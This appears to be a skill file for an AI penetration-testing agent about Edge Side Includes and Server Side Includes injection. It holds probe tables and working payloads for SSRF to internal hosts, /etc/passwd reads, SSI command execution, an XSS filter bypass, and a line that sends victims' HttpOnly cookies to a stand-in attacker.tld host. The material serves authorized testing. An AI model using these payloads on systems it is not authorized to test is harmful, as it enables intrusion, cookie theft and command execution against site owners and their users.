---
name: esi_ssi_injection
description: Edge Side Includes and Server Side Includes injection — detecting surrogate/cache processing of reflected markup and turning it into SSRF, cookie theft (HttpOnly bypass), XSS filter bypass or command execution
---

# ESI and SSI Injection

Some caches and servers parse markup **in the response body** before it reaches
the browser: ESI tags (`<esi:include>`) in Varnish, Squid, Akamai, Fastly,
Cloudflare Workers-based setups, F5, Oracle Web Cache; SSI directives
(`<!--#exec -->`) in Apache/nginx/IIS `.shtml`. If user input is reflected into a
processed response, your markup executes at the edge or on the server.

## Attack surface

- Any reflected parameter or stored field on pages served through a cache/CDN, especially if responses carry `Surrogate-Control: content="ESI/1.0"` or the stack fingerprints as Varnish/Akamai/F5/Squid.
- `.shtml`, `.stm`, `.shtm` pages, legacy Apache sites with `Options +Includes`, error pages and templates that include request data.

## Detection — probe and signal

Inject into a reflected parameter and look at the **raw response** (not the
rendered page):

| Payload | Vulnerable signal |
|---|---|
| `x<esi:include src="https://<interactsh>/esi"/>y` | callback from the edge's IP, and/or `xy` with the tag stripped from the response |
| `x<!--esi-->y` | response shows `xy` (comment processed) — ESI parsing present even when includes are blocked |
| `<esi:vars>$(HTTP_USER_AGENT)</esi:vars>` / `$(HTTP_COOKIE)` | your UA/cookies echoed — variable expansion |
| `<!--#echo var="DATE_LOCAL" -->` | a date appears — SSI |
| `<!--#printenv -->` | environment variables |
| `<!--#include virtual="/etc/passwd" -->` / `file=` | file content (SSI) |
| `<!--#exec cmd="id" -->` | command output (SSI `exec` enabled) — critical |

Implementation capabilities differ (Akamai/ Fastly / Varnish / Squid support
different variables and whether `include` may reach third-party hosts). Use the
`<!--esi-->` probe first; it's harmless and confirms parsing.

## Exploitation (ESI)

| Goal | Payload |
|---|---|
| SSRF to internal hosts | `<esi:include src="http://internal-host/admin"/>` (included content returned to you) |
| Steal HttpOnly cookies of a victim who views a stored/reflected page | `<esi:include src="https://attacker.tld/?c=$(HTTP_COOKIE)"/>` (or `$url_encode($(HTTP_COOKIE))` on Akamai) |
| XSS filter bypass | `<scr<!--esi-->ipt>alert(1)</scr<!--esi-->ipt>` — WAF sees no `<script>`, edge outputs one |
| Header injection | `<!--esi $add_header('Location','https://attacker.tld') -->` (Akamai) |

Reference: `search_payload_reference(query="edge side inclusion", topic="ssi_injection")`.

## Proof standard

- Raw response showing the tag consumed (or the `<!--esi-->` collapse), plus an out-of-band callback from the target's edge for includes.
- Cookie theft: demonstrate with **your own** victim account visiting the crafted URL; your listener shows that account's HttpOnly cookie.
- SSI exec: one harmless command (`id`) — stop there.

## Anti-patterns

- Reporting reflected `<esi:include>` text that is returned verbatim (not processed).
- Assuming SSRF reach without seeing included content or a callback.
- Exfiltrating real users' cookies — test with your accounts only.
